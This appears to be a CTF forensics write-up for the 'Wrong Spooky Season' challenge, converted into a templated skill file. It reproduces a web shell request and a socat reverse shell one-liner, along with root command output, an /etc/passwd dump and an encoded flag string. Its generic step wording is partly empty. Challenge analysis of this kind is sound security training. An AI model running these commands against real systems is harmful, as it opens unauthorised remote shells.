---
id: challenge-wrong-spooky-season-b52079
name: Wrong Spooky Season (0cbdd4)
description: Public ctf 11 write-up for Wrong Spooky Season.
category: forensics
triggers: [wrong spooky season, general, ctf 11, wrong, spooky, season]
tools: [socat, python]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-4c5b71290846
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Wrong Spooky Season

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-4c5b71290846.json` (`TECH-BCDE27808A9347DC`)
**Source validation:** `imported`

## When to use

- Wrong Spooky Season
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: GET /e4d1c32a56ca15b3.jsp?cmd=socat%20TCP:{target_ip}:1337%20EXEC:bash HTTP/1.1 Host: {target_ip}:8080 User-Agent: python-requests/2.28.1 Accept-Encoding: gzip, deflate Accept: */* Connection: keep-alive

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
socat TCP:{target_ip}:1337 EXEC:bash
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** id uid=0(root) gid=0(root) groups=0(root) groups root uname -r 5.18.0-kali7-amd64 cat /etc/passwd root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/n

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: ==gC9FSI5tGMwA3cfRjd0o2Xz0GNjNjYfR3c1p2Xn5WMyBXNfRjd0o2eCRFS Reverse SFRCe2o0djRfNXByMW5nX2p1c3RfYjNjNG0zX2o0djRfc3AwMGt5ISF9Cg== Base64 Decode <REDACTED_FLAG>

### 5. Documented command 5

Run the documented command 5 and inspect its output.

## Placeholders to review

`EXEC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
